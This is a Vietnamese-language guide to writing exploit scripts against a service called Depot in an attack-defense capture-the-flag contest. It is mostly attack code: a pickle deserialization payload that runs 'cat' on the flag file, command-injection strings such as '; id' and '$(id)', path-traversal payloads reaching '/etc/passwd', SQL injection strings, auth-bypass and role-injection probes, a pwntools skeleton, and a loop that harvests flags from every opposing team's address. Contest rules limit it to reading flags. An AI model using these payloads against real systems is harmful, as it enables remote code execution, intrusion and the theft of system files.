# Depot (9003) — Hướng dẫn viết script khai thác

> **Phạm vi và nguyên tắc:** chỉ dùng trong A-D với Depot của đội khác; chỉ đọc flag, không sửa/xoá dữ liệu, không restart/crash service, không DoS/flood. Test payload trên môi trường local trước khi gửi tới đội khác. Không dùng AI/LLM trong giờ thi. Depot **có flag tấn công** và mang chủ đề **Privilege Escalation**: ưu tiên kiểm tra auth/role, logic số học, deserialization, injection, path traversal, buffer overflow.

---

## 1. Mục tiêu khai thác Depot

- Xác định giao thức: text theo dòng hay binary (magic/opcode/length-prefix).
- Tìm lỗi theo thứ tự ưu tiên: auth/role bypass/leo quyền → deserialization/parse binary → integer overflow/underflow & lỗi logic kho vận → IDOR → injection/path traversal → buffer overflow/format string (nếu binary C).
- Lấy flag của tick hiện tại từ mỗi đối thủ, gom vào file và nộp ngay.

---

## 2. Bộ khung giao tiếp TCP

```python
import re
import socket
import time

FLAG_RE = re.compile(r"W1\{[^{}\r\n]+\}")


def recv_for(sock: socket.socket, wait: float = 0.8, max_bytes: int = 65536) -> bytes:
    sock.settimeout(wait)
    out = b""
    while len(out) < max_bytes:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        except OSError:
            break
        if not chunk:
            break
        out += chunk
    return out


def tcp_session(host: str, port: int, lines: list[str],
                wait: float = 0.8, timeout: float = 5.0) -> tuple[bytes, bytes]:
    banner = b""
    outputs = []
    with socket.create_connection((host, port), timeout=timeout) as s:
        banner = recv_for(s, 0.5)
        for line in lines:
            s.sendall((line + "\n").encode() if isinstance(line, str) else line)
            time.sleep(0.05)
            outputs.append(recv_for(s, wait))
    return banner, b"".join(outputs)


def extract_flag(text: str) -> str | None:
    m = FLAG_RE.search(text)
    return m.group(0) if m else None
```

---

## 3. Nhận dạng giao thức

```python
def identify_protocol(host: str, port: int = 9003):
    with socket.create_connection((host, port), timeout=5) as s:
        s.settimeout(1.0)
        try:
            data = s.recv(4096)
        except socket.timeout:
            data = b""
        print("BANNER repr:", repr(data))
        print("BANNER hex :", data.hex())
    # Thử lệnh text đơn giản nếu banner gợi ý text
    banner, out = tcp_session(host, port, ["HELP", "STATUS", "?"])
    print("UTF-8 decode:", out.decode("utf-8", "replace")[:1000])
    print("RAW hex:", out.hex()[:500])
```

- Nếu banner/response đọc được dạng text: dùng khung text như trên.
- Nếu response là binary: ghi lại `repr`/hex, tìm magic, opcode, độ dài; đọc tài liệu/source để biết cấu trúc frame.

---

## 4. Auth/role bypass và leo quyền logic

### 4.1. Thử lệnh đặc quyền trước khi xác thực

```python
ADMIN_COMMANDS = [
    "ADMIN", "ADMIN_AUDIT", "ADMIN LIST", "RESET_STOCK", "EXPORT_ALL",
    "DUMP", "DEBUG", "ROLE admin", "WHOAMI", "LIST_ALL",
]

def probe_preauth(host: str, port: int, commands: list[str]):
    for cmd in commands:
        try:
            _, out = tcp_session(host, port, [cmd], wait=0.8)
        except OSError as e:
            print("[!] lỗi kết nối:", e)
            continue
        text = out.decode("utf-8", "replace")
        print(f"{cmd!r} -> {text[:200]!r}")
        time.sleep(0.08)
```

- Thử các lệnh này sau khi kết nối mà chưa `AUTH`/`LOGIN`.
- Quan sát thông báo: nếu trả dữ liệu thay vì `ERR auth required`/`ERR forbidden` → có thể thiếu kiểm tra quyền.

### 4.2. Thử role/field từ client

```python
ROLE_PAYLOADS = [
    '{"lot":"lot-1","role":"admin"}',
    '{"lot":"lot-1","is_admin":true}',
    '{"lot":"lot-1","user":"admin"}',
    '{"user":"admin","pass":"admin"}',
    'LOGIN admin admin',
    'AUTH admin',
    'SETROLE admin',
]

def probe_role_fields(host: str, port: int, payloads: list[str]):
    for p in payloads:
        try:
            _, out = tcp_session(host, port, [p], wait=0.8)
        except OSError:
            continue
        print(f"{p!r} -> {out[:200]!r}")
        time.sleep(0.08)
```

- Thử tài khoản mặc định (`admin/admin`, `guest/guest`, `root/root`) nếu source có login.
- Nếu service dùng JSON/base64 trong lệnh `IMPORT`, thử thêm field `role`/`is_admin`/`user` (xem mục 5).

---

## 5. Deserialization (pickle/YAML) và parse dữ liệu

Khi source cho thấy lệnh `IMPORT`/`LOAD` nhận base64 hoặc dữ liệu tuỳ ý và dùng `pickle.loads`/`yaml.load`/`jsonpickle`:

```python
import base64
import os
import pickle
import subprocess

# Thay đường dẫn flag theo source/tài liệu; test trên local trước.
FLAG_PATH = "flag.txt"

class PickleRCE:
    def __reduce__(self):
        # Khi unpickle sẽ chạy lệnh đọc file flag
        return (subprocess.check_output, (["cat", FLAG_PATH],))

payload = base64.b64encode(pickle.dumps(PickleRCE())).decode()
print(payload)   # gửi dòng: IMPORT <payload> (hoặc lệnh tương ứng theo source)
```

Gửi và đọc phản hồi:

```python
def probe_pickle(host: str, port: int, command: str, payload_b64: str):
    line = f"{command} {payload_b64}"
    _, out = tcp_session(host, port, [line], wait=1.0)
    text = out.decode("utf-8", "replace")
    print("[resp]", text[:500])
    return extract_flag(text)
```

- Nếu service trả flag trực tiếp/gián tiếp trong output (repr/str object), regex `W1{...}` sẽ bắt được.
- YAML probe: `!!python/object/apply:os.system` hoặc đọc file nếu `yaml.load` không an toàn; thay bằng payload phù hợp thư viện trong source.
- Không gửi payload ghi/xoá file hoặc mở reverse shell tới service đối thủ; chỉ đọc flag.

### 5.1. Parse binary/length field

Nếu protocol binary, ghi lại cấu trúc frame từ source/tài liệu rồi gửi từng frame bằng `struct`:

```python
import struct

def send_frame(host: str, port: int, body: bytes, opcode: int = 1):
    frame = struct.pack("<II", opcode, len(body)) + body
    with socket.create_connection((host, port), timeout=5) as s:
        s.settimeout(1.0)
        try:
            print("banner:", s.recv(4096))
        except socket.timeout:
            pass
        s.sendall(frame)
        time.sleep(0.1)
        data = recv_for(s, 1.0)
        print("resp:", data, data.hex())
        return data
```

- Kiểm tra các biến thể frame length 0, nhỏ hơn thực tế, lớn hơn thực tế, rất lớn, trailing bytes — chỉ trên local trước; không gửi payload gây crash tới đội khác.
- `opcode`/magic/endianness phải lấy từ source thực tế; đoạn trên chỉ minh hoạ cách gửi frame.

---

## 6. Integer overflow/underflow và lỗi logic kho vận

### 6.1. Bộ giá trị biên cần thử

```python
BOUNDARY_VALUES = [
    "0", "-1", "1", "2", "-100", "100", "1000",
    "2147483647", "2147483648", "-2147483648", "-2147483649",
    "9223372036854775807", "9223372036854775808",
    "999999999999999999999999999999",
    "NaN", "inf", "-inf",
]
```

### 6.2. Thử lệnh điều chỉnh/import với giá trị biên

```python
def probe_boundaries(host: str, port: int, template: str, values: list[str]):
    # template ví dụ: "ADJUST lot-1 {v}" hoặc "SETQTY lot-1 {v}"
    for v in values:
        line = template.format(v=v)
        try:
            _, out = tcp_session(host, port, [line], wait=0.8)
        except OSError:
            continue
        print(f"{line[:60]!r} -> {out[:200]!r}")
        time.sleep(0.06)
```

- Quan sát lỗi logic: số âm được chấp nhận, tồn kho tăng vượt giới hạn, tràn về giá trị lớn, cộng dồn delta vô hạn, thay đổi được trạng thái/lot không thuộc quyền.
- Nếu lỗi logic cho phép thao túng dữ liệu để lộ flag (ví dụ trigger function/record đặc biệt), đọc source để xác định đúng chuỗi lệnh.

---

## 7. IDOR, command injection, path traversal, SQLi

### 7.1. IDOR/object không thuộc quyền

```python
def probe_ids(host: str, port: int, command: str, ids: list[str]):
    for x in ids:
        line = f"{command} {x}"
        try:
            _, out = tcp_session(host, port, [line], wait=0.8)
        except OSError:
            continue
        print(f"{line!r} -> {out[:200]!r}")
        time.sleep(0.06)

probe_ids("127.0.0.1", 9003, "GETLOT", ["1", "2", "3", "0", "-1", "../flag"])
```

### 7.2. Command injection

Payload gợi ý (thay `CMD` bằng lệnh đọc flag sau khi biết đường dẫn):

```python
CMD_INJECTION_PAYLOADS = [
    "; id", "| id", "&& id", "$(id)", "`id`",
    "; echo MARK", "$(echo MARK)", "\nid",
]
```

Script kiểm tra tương tự Ember: gửi `f"{command} {payload}"`, tìm `MARK`/`uid=`/flag trong phản hồi; không gửi payload phá hoại.

### 7.3. Path traversal

```python
PATH_PAYLOADS = [
    "../flag.txt", "../../flag.txt", "../../../etc/passwd",
    "..%2fflag.txt", "....//flag.txt", "/etc/passwd",
]
```

Gửi qua lệnh đọc file/export/lot nếu có; tìm flag trong response hoặc trong lỗi (đường dẫn lộ ra).

### 7.4. SQL injection

Thử `'`, `"`, `' OR 1=1--`, `' UNION SELECT ...` ở các lệnh tìm kiếm/lọc nếu service dùng DB. Ưu tiên đọc bảng chứa secret/flag theo tài liệu/source.

---

## 8. Binary exploitation (nếu Depot là binary C/C++)

```bash
file depot
checksec --file=depot
strings -n 6 depot | head -100
objdump -d -M intel depot | less
```

Khung pwntools (cần offset/hàm `win` xác định từ local):

```python
from pwn import *

context.binary = elf = ELF("./depot", checksec=False)

def exploit(host: str, port: int):
    io = remote(host, port)
    # Cấu trúc frame/prompt tuỳ protocol thực tế; đọc banner trước
    # payload = flat({offset: p64(win_addr)})
    payload = b"A" * 0
    io.sendline(payload)
    data = io.recvrepeat(1)
    io.close()
    return data.decode("utf-8", "replace")
```

- Tìm offset bằng cyclic/pattern trên local; xác định hàm đọc flag/`system`/`execve` trong binary.
- Chỉ gửi payload đã kiểm chứng trên local; không gửi payload gây crash tới đội khác.
- Nếu binary khó, quay lại các lỗi logic/deserialization/injection ở trên.

---

## 9. Script chạy tự động nhiều đội (mẫu)

```python
#!/usr/bin/env python3
"""Khung chạy exploit Depot cho nhiều đội — chỉ đọc flag, giới hạn tần suất."""
import re, socket, time

FLAG_RE = re.compile(r"W1\{[^{}\r\n]+\}")
TARGETS = [f"10.60.{i}.10" for i in range(1, 8)]
SELF_IP = "10.60.X.10"   # đổi thành IP đội mình
PORT = 9003

def recv_for(s, wait=0.8):
    s.settimeout(wait)
    out = b""
    while True:
        try:
            d = s.recv(4096)
        except socket.timeout:
            break
        if not d:
            break
        out += d
    return out

def exploit_one(host: str) -> set[str]:
    flags = set()
    try:
        with socket.create_connection((host, PORT), timeout=4) as s:
            s.settimeout(0.5)
            try:
                s.recv(4096)
            except socket.timeout:
                pass
            # Thay bằng lệnh/payload đã kiểm chứng từ source thật:
            lines = ["HELP", "STATUS"]
            for line in lines:
                s.sendall((line + "\n").encode())
                time.sleep(0.1)
                data = recv_for(s, 0.8).decode("utf-8", "replace")
                flags.update(FLAG_RE.findall(data))
    except OSError as e:
        print(f"[!] {host}: {e}")
    return flags

if __name__ == "__main__":
    all_flags = set()
    for host in TARGETS:
        if host == SELF_IP:
            continue
        got = exploit_one(host)
        print(host, sorted(got))
        all_flags.update(got)
        time.sleep(0.2)
    with open("flags_depot.txt", "w", encoding="utf-8") as f:
        for fl in sorted(all_flags):
            f.write(fl + "\n")
    print("Tổng flag:", len(all_flags))
```

Sau khi có file flag:

```bash
python3 scripts/submit_flags.py --file flags_depot.txt
```

---

## 10. Trình tự thao tác và ghi chú

1. Đọc source/tài liệu Depot thật: xác định protocol (text/binary), bảng lệnh/opcode, chỗ auth/role, parse số/độ dài, deserialize, vị trí flag.
2. Kết nối local/đội mình để nhận dạng banner, response và thử lệnh cơ bản.
3. Thử lần lượt: auth/role bypass → deserialization/parse binary → số học/logic → IDOR/injection/path traversal → binary exploitation.
4. Khi có payload đọc flag, kiểm tra local trước, rồi chạy cho 6 đối thủ; gom flag duy nhất vào file theo round.
5. Nộp ngay trước khi hết tick bằng `scripts/submit_flags.py`; xử lý `OLD`/`DUP` đúng giao thức.
6. Không gửi payload làm crash/treo service đối thủ; không sửa/xoá dữ liệu; không chia sẻ flag/exploit ra ngoài đội.
